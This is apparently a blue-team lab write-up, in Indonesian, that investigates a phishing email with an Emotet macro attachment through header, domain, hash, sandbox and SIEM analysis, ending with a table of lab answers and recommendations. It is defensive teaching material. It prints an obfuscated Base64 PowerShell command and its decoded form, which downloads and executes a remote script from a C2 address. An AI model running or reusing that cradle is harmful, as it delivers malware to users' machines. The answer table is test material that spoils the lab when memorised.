# 🚩 Phishing Email Analysis — Write-up

| Field | Detail |
|-------|--------|
| **Platform** | BlueTeamLabs Online |
| **Category** | Email Forensics / Threat Intelligence |
| **Difficulty** | Easy |
| **Date** | 2025-02-03 |
| **Tools Used** | MXToolbox, VirusTotal, CyberChef, Any.run, PhishTool |
| **MITRE ATT&CK** | T1566.001 — Phishing: Spearphishing Attachment |

---

## 📋 Deskripsi Kasus

> SOC menerima laporan dari karyawan divisi Finance bahwa mereka menerima email mencurigakan yang mengklaim dari "Bank Central" meminta verifikasi akun. Email tersebut mengandung attachment `Invoice_2025.xlsx`. Investigasi diminta untuk menentukan apakah email ini berbahaya dan apakah ada aksi yang perlu segera diambil.

---

## 🔍 Proses Investigasi

### Step 1: Analisis Header Email

Pertama, saya minta raw email header dari mail gateway dan analisis menggunakan MXToolbox.

**Header yang mencurigakan:**
```
From: "Bank Central" <noreply@bankcentral-verify.com>
Reply-To: attacker@gmail.com
Received: from mail.bankcentral-verify.com (185.234.219.33)
X-Originating-IP: 185.234.219.33
SPF: FAIL
DKIM: FAIL
DMARC: FAIL
```

🚨 **Red Flags:**
- Domain pengirim `bankcentral-verify.com` ≠ domain resmi bank
- SPF, DKIM, DMARC semua **FAIL** — email tidak terautentikasi
- Reply-To berbeda dari From (teknik umum phishing)

---

### Step 2: Analisis Domain Pengirim

```bash
# Cek kapan domain dibuat
whois bankcentral-verify.com
```

```
Domain Name: BANKCENTRAL-VERIFY.COM
Creation Date: 2025-01-28T03:15:00Z   ← Domain baru! 8 hari sebelum serangan
Registrar: NameCheap
Registrant Country: RU
```

**Temuan:** Domain baru dibuat 8 hari sebelum serangan, menggunakan privacy protection — sangat mencurigakan.

---

### Step 3: Analisis Attachment

```bash
# Hitung hash file untuk lookup di threat intel
md5sum Invoice_2025.xlsx
sha256sum Invoice_2025.xlsx
```

```
MD5    : a1b2c3d4e5f6789012345678abcdef01
SHA256 : 3f4a5b6c7d8e9f0a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4
```

**VirusTotal Result:**
```
Detection Ratio : 38/65 engines flagged as malicious
Threat Name     : Trojan.Emotet / Macro.Downloader
File Type       : Excel with embedded macros
```

🚨 **38 dari 65 antivirus engine mendeteksi file ini sebagai malicious!**

---

### Step 4: Analisis Dinamis di Sandbox (Any.run)

Setelah upload ke Any.run sandbox:

```
Process Tree:
excel.exe
  └── powershell.exe
        └── cmd.exe
              └── mshta.exe
                    └── [Network Connection to 45.153.160.2:443]
```

**Aktivitas mencurigakan:**
- Excel membuka PowerShell (teknik macro execution)
- PowerShell mencoba koneksi ke IP `45.153.160.2` (diketahui sebagai C2 Emotet)
- `mshta.exe` digunakan untuk execute payload dari remote URL

---

### Step 5: Threat Intelligence

**IP C2 (45.153.160.2):**
```
AbuseIPDB Score : 95% malicious
Tags            : Emotet C2, Botnet
Country         : Netherlands
Last Activity   : Active
```

**Cek OSINT menggunakan CyberChef (decode PowerShell obfuscation):**
```powershell
# Original obfuscated command (dari sandbox):
& ([ScriptBlock]::Create([System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('cABvAHcAZQByAHMAaABlAGwAbAAgAC0AZQB4AGUAYwAgAGIAeQBwAGEAcwBzACAALQBjACAAIgBpAGUAeAAgACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAHMAeQBzAHQAZQBtAC4AbgBlAHQALgB3AGUAYgBjAGwAaQBlAG4AdAApAC4AZABvAHcAbgBsAG8AYQBkAHMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADQANQAuADEANQAzAC4AMQA2ADAALgAyAC8AcABhAHkAbABvAGEAZAAuAHAAcwAxACcAKQAiAA=='))))

# Setelah di-decode dengan CyberChef (Base64 → UTF-16LE):
powershell -exec bypass -c "iex (new-object system.net.webclient).downloadstring('http://45.153.160.2/payload.ps1')"
```

Payload mencoba download script PowerShell dari C2 server Emotet.

---

### Step 6: Cek Apakah Ada Karyawan yang Terdampak

```splunk
# Query di SIEM — cek siapa yang buka attachment ini
index=email_gateway filename="Invoice_2025.xlsx"
| table src_user, recipient, timestamp, action_taken

# Cek apakah ada koneksi ke C2
index=proxy OR index=firewall dest_ip="45.153.160.2"
| table src_ip, src_user, timestamp, url, action
```

**Hasil:** 3 karyawan Finance membuka email, **1 karyawan** (`diana@company.com`) membuka attachment → terdeteksi koneksi ke C2 IP.

---

## ✅ Jawaban / Flags

| Pertanyaan | Jawaban |
|-----------|---------|
| Jenis serangan | Spearphishing dengan malicious attachment |
| Malware family | Emotet (Trojan Downloader) |
| Domain pengirim | `bankcentral-verify.com` |
| IP C2 | `45.153.160.2` |
| File hash (MD5) | `a1b2c3d4e5f6789012345678abcdef01` |
| Teknik MITRE | `T1566.001` |
| Karyawan terdampak | `diana@company.com` |
| Aksi PowerShell | Download & execute remote script dari C2 |

---

## 🎯 Lessons Learned

1. **Header analysis adalah first step wajib** — SPF/DKIM/DMARC failure langsung jadi red flag utama.
2. **Domain umur muda = suspicious** — domain kurang dari 30 hari untuk komunikasi "resmi" sangat tidak wajar.
3. **Sandbox analysis mengungkap behavior** yang tidak terlihat dari static analysis saja.
4. **CyberChef sangat powerful** untuk decode/deobfuscate payload dalam investigasi.
5. **SIEM correlation penting** — tanpa query SIEM, kita tidak tahu siapa yang terdampak.

---

## 🛡️ Rekomendasi

1. **Isolasi workstation** `diana@company.com` segera untuk forensik lebih lanjut
2. **Block IP C2** `45.153.160.2` di seluruh firewall
3. **Block domain** `bankcentral-verify.com` di email gateway dan proxy
4. **Full scan** semua endpoint dengan EDR
5. **Security awareness training** untuk tim Finance
6. Aktifkan **macro blocking policy** di Microsoft Office via GPO

---

## 🔗 Referensi

- [MITRE ATT&CK T1566.001](https://attack.mitre.org/techniques/T1566/001/)
- [Emotet Malware Analysis — ANY.RUN](https://any.run)
- [CyberChef](https://gchq.github.io/CyberChef/)
- [PhishTool Documentation](https://www.phishtool.com)
